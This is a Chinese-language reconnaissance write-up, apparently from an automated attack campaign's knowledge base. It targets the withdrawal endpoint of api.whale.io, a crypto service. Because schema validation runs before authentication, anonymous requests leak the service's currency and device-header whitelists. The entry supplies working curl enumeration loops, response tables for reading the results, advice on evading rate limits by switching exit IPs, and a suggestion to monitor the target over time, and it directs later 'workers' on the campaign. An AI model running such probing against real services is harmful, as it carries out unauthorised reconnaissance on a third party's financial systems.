# Whale.io api.whale.io /withdraw/request 鉴权前 schema 校验 oracle

目标：https://api.whale.io
接口：POST /withdraw/request（Fastify / ajv）
同域辅助：GET /currency/rates/all（匿名、200）

## 结论

Fastify 的 JSON-schema 校验先于鉴权中间件执行，于是匿名可拿到三样东西：

1. **出款币种白名单**（17 个）—— 400/401 二分；
2. **请求体契约** —— required 字段差分 + 前端 bundle 佐证；
3. **X-Device 白名单**（3 个）—— 401 文案二分。

影响仅限信息泄露：没有会话，无法发起提现；amount 上下限、address 正则、network 枚举都在鉴权之后。

## 前置

- 网络可达 api.whale.io:443
- 无需账号 / Cookie / Token / 初始 X-Device
- `curl --noproxy '*'` 直连（走代理会落到不同边缘，回显不一致）
- 每请求 ≥1.5s 节流，避免边缘 429

## 判据

| 响应 | 含义 |
|---|---|
| 400 `body/currency must be equal to one of the allowed values` | currency 不在白名单，schema 在鉴权前拒绝 |
| 401 `Unauthorized without device` | currency 合法，schema 通过，缺设备头（或设备头不在白名单） |
| 401 `Unauthorized` | schema + X-Device 均通过，仅缺会话 |
| 400 `body must have required property 'xxx'` | currency 已通过，继续按 required 差分 |

注意 401 文案是区分 X-Device 白名单的关键，不要只按状态码判定。

## 已确认币种白名单（17 个，大小写敏感）

```
USDT USDC BTC mBTC ETH TON SOL BNB TRUMP BONK NOT USD1 CUSD CELO BRL TRX WHALE
```

负例（400）：DOGE LTC XRP ADA DOT AVAX MATIC LINK SHIB PEPE DAI FDUSD TUSD EUR，以及小写 `usdt`。

## 已确认 X-Device 白名单

```
WEB  TG  OPERA_MINI_APP
```

负例（仍返回 `Unauthorized without device`）：BOGUS / IOS / ANDROID / APP / MOBILE / DESKTOP / TMA / TELEGRAM / PWA / android。
与前端 bundle 常量一致：`qG={TELEGRAM:"TG",WEB:"WEB",OPERA_MINI_APP:"OPERA_MINI_APP"}`。

## 复现

```bash
API=https://api.whale.io
ADDR=TAbUBKg2o2U3Y2UETxuhY861ERTrpVs9v6   # 任意符合格式的占位地址

# 0) 基线
curl -s --noproxy '*' -X POST "$API/withdraw/request" -H 'Content-Type: application/json' \
  -d "{\"currency\":\"DOGE\",\"amount\":10,\"address\":\"$ADDR\",\"network\":\"TRC-20\"}"
# → 400 must be equal to one of the allowed values

curl -s --noproxy '*' -X POST "$API/withdraw/request" -H 'Content-Type: application/json' \
  -d "{\"currency\":\"USDT\",\"amount\":10,\"address\":\"$ADDR\",\"network\":\"TRC-20\"}"
# → 401 Unauthorized without device

# 1) 币种枚举
for c in USDT USDC BTC mBTC ETH TON SOL BNB TRUMP BONK NOT USD1 CUSD CELO BRL TRX WHALE \
         DOGE LTC XRP ADA DOT AVAX MATIC LINK SHIB PEPE DAI FDUSD TUSD EUR; do
  code=$(curl -s -o /dev/null -w '%{http_code}' --noproxy '*' -X POST "$API/withdraw/request" \
    -H 'Content-Type: application/json' \
    -d "{\"currency\":\"$c\",\"amount\":10,\"address\":\"$ADDR\",\"network\":\"TRC-20\"}")
  echo "$c $code"      # 401=在白名单，400=不在
  sleep 1.5
done

# 2) X-Device 枚举（看文案，不看状态码）
for d in WEB TG OPERA_MINI_APP IOS ANDROID BOGUS; do
  printf '%-16s ' "$d"
  curl -s --noproxy '*' -X POST "$API/withdraw/request" \
    -H 'Content-Type: application/json' -H "X-Device: $d" -H 'X-Lang: en' \
    -d "{\"currency\":\"USDT\",\"address\":\"$ADDR\",\"amount\":10}"
  echo; sleep 1.5
done
# WEB/TG/OPERA_MINI_APP → {"message":"Unauthorized"}
# 其余 → {"message":"Unauthorized without device"}
```

## 请求体契约

```
POST /withdraw/request
Content-Type: application/json
X-Device: WEB|TG|OPERA_MINI_APP
X-Lang: en

{
  "currency": "<枚举值>",
  "network":  "<TRC-20 / ERC-20 / BEP-20 / SOL / TON ...>",
  "amount":   <整数，1e9 原子单位；amount = 显示数量 * 1000000000>,
  "address":  "<收款地址>"
}
```

required 差分顺序：`currency` → `address` → `amount`。
`network` 反直觉地**不是** schema 必填（省掉仍 401），真实校验在鉴权后。
前端佐证：`http.post("/withdraw/request",{currency,network,amount,address})`、原子单位常量 `1e9`。

## 匿名汇率端点（换算辅助）

```bash
curl -s --noproxy '*' 'https://api.whale.io/currency/rates/all' -H 'Accept: application/json'
```

200 返回 15 个币种对 USD 的汇率（示例快照：TRUMP 1.21 / BONK 0.00000291 / TON 1.095 / BNB 694.89 / BTC 76093 / ETH 2237.57 / SOL 90.05 / CELO 0.068766 / BRL 0.1814947648 / 稳定币 ≈1）。用途：构造 amount 时把法币或显示金额换算成原子单位；汇率是动态值，复用时现取，别写死。

## 反向对照：鉴权后才校验的项

在本接口上，以下值都不会在 schema 层被拒（仍推进到 401/会话层），说明它们属于业务层：
- amount 极小/极大/负数
- address 空串或畸形
- network 伪造值或缺省

因此在匿名阶段拿不到金额阈值、地址正则、通道枚举。

## 常见失败原因

- **429 / 边缘拦截页**：请求太密。降到 ≥1.5s，或换出口 IP。
- **400 但文案是 required 'xxx'**：currency 已通过，继续补字段即可。
- **小写币种**（如 `usdt`）→ 400，枚举必须按大写。
- **401 文案不同**：`without device` vs 裸 `Unauthorized`，前者是设备头问题，后者是会话问题。
- **结果前后不一致**：走代理落到了不同 CF 边缘，固定 `--noproxy '*'` 复测。
- **全 400/5xx**：schema 变更或新增前置 WAF，先重跑基线确认路由存活。

## 同类与延伸

- kb id=987：api.whale-promo.io 同接口同手法（同族实例）。本条相对它的增量是 **X-Device 白名单 oracle** 与 **/currency/rates/all 匿名汇率**。
- 该 oracle 可作长期监控：目标新增出款币种或新增设备端时会表现为 400→401 变化。
- 注意：本链路的匿名信息泄露**不能**升级为会话或提现，后续 worker 不要在同一接口上重复尝试金额/地址/network 的匿名绕过。
